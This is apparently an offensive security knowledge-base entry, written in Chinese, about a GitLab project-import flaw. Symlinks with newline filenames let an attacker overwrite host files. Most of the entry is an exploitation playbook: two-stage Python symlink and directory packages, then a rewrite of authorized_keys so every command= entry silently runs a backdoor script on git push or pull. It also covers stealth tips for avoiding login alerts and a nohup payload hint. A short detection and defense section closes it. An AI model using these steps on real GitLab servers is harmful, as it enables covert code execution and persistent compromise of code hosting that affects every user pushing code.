---
id: web-generic-gitlab-import-symlink-newline-file-overwrite-authorized-keys
title: GitLab 项目导入软链接 + 换行文件名任意文件覆盖：改写 /var/opt/gitlab/.ssh/authorized_keys 的 command=，用户 git push/pull 时触发后门
type: scenario
domain: web
path: web/generic
technique: gitlab-import-symlink-newline-arbitrary-file-overwrite
tags:
- gitlab
- arbitrary-file-write
- symlink
- import-export
- authorized-keys
- persistence
- rce
- code-audit
cve: []
severity: critical
confidence: medium
affected_versions: GitLab >= 8.9.0（原文标记）；修复版本 11.0.4、10.8.6、10.7.7（原文标记）
status: verified
created: '2026-11-22'
updated: '2026-11-22'
verification:
  verified_by: verifier-V1006
  verified_at: '2026-11-22T04:04:56+08:00'
  notes: 已对照原文与图02/03（本次补读）核对：影响版本 >=8.9.0、修复 11.0.4/10.8.6/10.7.7、os.symlink 指向 /var/opt/gitlab 的换行名软链接（图02 显示 .换行evil -> /var/opt/gitlab）、第二阶段 os.makedirs 换行目录并在 .nevil/.ssh/authorized_keys 写入（图03 tar 清单含 uploads/.nevil/.ssh/authorized_keys）、authorized_keys 的 command= 插入 ;bash /var/tmp/gitlab.sh 且静默不阻塞、push/pull 触发均与原文一致。affected_versions 按原文标记保留；无 sources/source_url/文章ID；dedup top 为自身，CVE-2016-9086 软链接读取卡目的不同（读 vs 写），均保留；dup-scan 无本篇 pair。未验证点：原文未展示导入请求与最终命令执行，未复跑。
url: /docs/web/generic/web-generic-gitlab-import-symlink-newline-file-overwrite-authorized-keys/
draft: false
kb_aliases:
- GitLab 任意文件覆盖
- 项目导入软链接覆盖
- 换行文件名软链接
- authorized_keys command 后门
- git push 触发后门
- GitLab issue 49133
---

## 一句话结论

GitLab 8.9.0+ 的项目导入导出功能解压 tar 包时未正确处理软链接：先导入一个包含指向 `/var/opt/gitlab` 的软链接（文件名带换行符，如 `.\nevil`）的项目并删除项目，软链接会保留在 `shared/tmp/project_exports`；再导入第二个包含目录 `.\nevil` 及目标文件路径的包，写入操作就会顺着软链接落到宿主机任意路径。攻击者可先任意文件读取拿到 `/var/opt/gitlab/.ssh/authorized_keys` 原文，再把每个 `command="...gitlab-shell key-N"` 改成 `command="... ;bash /var/tmp/gitlab.sh >/dev/null 2>&1"` 并覆盖回去——用户下次 git push/pull 时 gitlab-shell 执行该 command，后门脚本被触发，且不新增 SSH 登录、不破坏用户认证。

## 原理

- **两阶段软链接**：
  1. 第一包：`os.symlink("/var/opt/gitlab", ".\nevil")`（文件名含换行），上传导入成功后执行 `Remove Project`；GitLab 在 `shared/tmp/project_exports/<...>/uploads/` 保留该软链接（uploads 目录权限 555，防止被清理）。
  2. 第二包：`os.makedirs(".\nevil")` 并建立要写入的目录/文件（如 `.ssh/authorized_keys`），导入时写入路径经过软链接，实际写到宿主机 `/var/opt/gitlab/...`。
- **换行符的作用**：文件/目录名以换行开头，使 GitLab 的解压/路径处理与目标路径拼接产生歧义或绕过（原文 issue 49133 / 41757 的行为），最终目标路径解析为软链接下的宿主机路径。
- **覆盖 authorized_keys 做后门**：GitLab 的 Git SSH 访问使用固定公钥文件 `/var/opt/gitlab/.ssh/authorized_keys`，每行形如
  `command="/opt/gitlab/embedded/service/gitlab-shell/bin/gitlab-shell key-133",no-port-forwarding,... ssh-rsa ...`
  先用任意文件读取（如 GitignoreTemplate 穿越，见关联卡）取得全部行；把后门追加进对应行的 command 中：
  `command="/opt/gitlab/embedded/service/gitlab-shell/bin/gitlab-shell key-133 ;bash /var/tmp/gitlab.sh >/dev/null 2>&1",...`
  覆盖写回后，用户 push/pull 时 sshd 执行该 command，先跑后门脚本再走 gitlab-shell（或反之），认证与代码托管功能保持正常。
- **为什么隐蔽**：
  - 不新增 SSH 公钥、不改用户密码，异地 SSH 登录告警不会触发；
  - 后门在用户正常 git 操作时执行，绑定真实业务流量；
  - 后门脚本必须无输出且不阻塞（`>/dev/null 2>&1`、后台化），否则会影响 git 功能并暴露（原文特别强调）。
- **危害**：任意文件覆盖（可改配置、计划任务、authorized_keys、systemd 单元等）最终导致以 GitLab 服务用户身份的代码执行与持久化；覆盖 authorized_keys 的版本完全不依赖登录行为。

## 触发条件

- GitLab >= 8.9.0 且 < 修复版本 11.0.4 / 10.8.6 / 10.7.7（原文标记）。
- 项目导入功能开启（8.13 后普通用户可用；更早需管理员开启），攻击者有可用账号/token。
- 攻击者能读取 `/var/opt/gitlab/.ssh/authorized_keys`（配合任意文件读取漏洞）或能猜测/构造目标文件内容。
- 目标用户会通过 SSH 执行 git push/pull（GitLab 常规使用方式）；后门脚本路径可写（如 `/var/tmp/gitlab.sh`）。

## 利用步骤

1. 用任意文件读取取得 `/var/opt/gitlab/.ssh/authorized_keys` 全文，复制每行并在 `gitlab-shell key-N` 后插入 `;bash /var/tmp/gitlab.sh >/dev/null 2>&1`（保持其余 `no-port-forwarding...` 选项不变）。
2. 第一包：创建 `.\nevil -> /var/opt/gitlab` 软链接，打包上传导入；导入成功后 `Remove Project`，确认软链接残留在 project_exports 的 uploads 下。
3. 第二包：创建目录 `.\nevil`，在 `.\nevil/.ssh/authorized_keys` 写入修改后的 authorized_keys，打包上传导入，写入经软链接落到宿主机。
4. 通过可写路径（web shell/上传/其他漏洞）或第二包顺带写入 `/var/tmp/gitlab.sh` 后门脚本，确保脚本无输出、不阻塞（如 `nohup bash -c '...' >/dev/null 2>&1 &`）。
5. 等待/诱导用户执行 git push/pull；sshd 触发 command 执行后门，攻击者获得以 git 用户权限的命令执行/回连。
6. 验证 git 功能未被破坏（脚本静默），必要时清理项目与临时文件。

## PoC

```python
# 第一阶段：软链接包
import os
os.symlink("/var/opt/gitlab", ".\nevil")
# 打包 ./ 内容为 tar.gz，经 GitLab 导入接口上传；导入后 Remove Project，软链接保留

# 第二阶段：目录包（写入目标文件）
import os
os.makedirs(".\nevil")
# 在 .\nevil/.ssh/ 下放置修改后的 authorized_keys 后打包导入
```

```text
# 覆盖后的 authorized_keys 行（在原始 command 中插入后门）
command="/opt/gitlab/embedded/service/gitlab-shell/bin/gitlab-shell key-133 ;bash /var/tmp/gitlab.sh >/dev/null 2>&1",no-port-forwarding,no-X11-forwarding,no-agent-forwarding,no-pty ssh-rsa AAAA...
```

说明：原文引用 GitLab issue 49133/41757 与 chybeta 的复现步骤，并给出两阶段软链接/目录截图（图 02/03）；具体导入请求与最终命令执行未在原文中展示，confidence 标 medium。

## 变体与关联

- 变体：目标文件可换成 cron、systemd 单元、GitLab 配置（`gitlab.rb`）等；后门触发点也可换成 GitLab 的 hooks/CI 配置。
- 关联：[[web-generic-file-inclusion-gitlab-gitignore-template-api-traversal-symlink-read]]（同环境的任意文件读取，用于取 authorized_keys 原文）；[[web-generic-gitlab-cve-2016-9086-import-symlink-arbitrary-file-read]]（同一导入软链接机制的文件读取版，8.9-8.13）。
- 边界：修复版本（11.0.4/10.8.6/10.7.7）拒绝软链接/换行路径；导入功能关闭；后门脚本有输出/阻塞会被用户发现并破坏 git 功能；uploads 目录不可写/软链接被清理时失效。

## 检测与防御

- 检测：导入包中出现软链接、文件名含 `\n`/`\r`、路径穿越条目；项目导入后 `shared/tmp/project_exports` 残留指向 `/var/opt/gitlab` 等系统路径的软链接；`/var/opt/gitlab/.ssh/authorized_keys` 的 command 中出现额外 shell 语句；git 用户派生异常子进程。
- 防御：升级到修复版本；导入解压时拒绝软链接/硬链接与含换行等控制字符的文件名，并对最终路径做 `realpath` 前缀校验；限制项目导入权限；对 authorized_keys 与 GitLab 配置做完整性监控；后门排查时检查 command= 中的分号与额外命令。
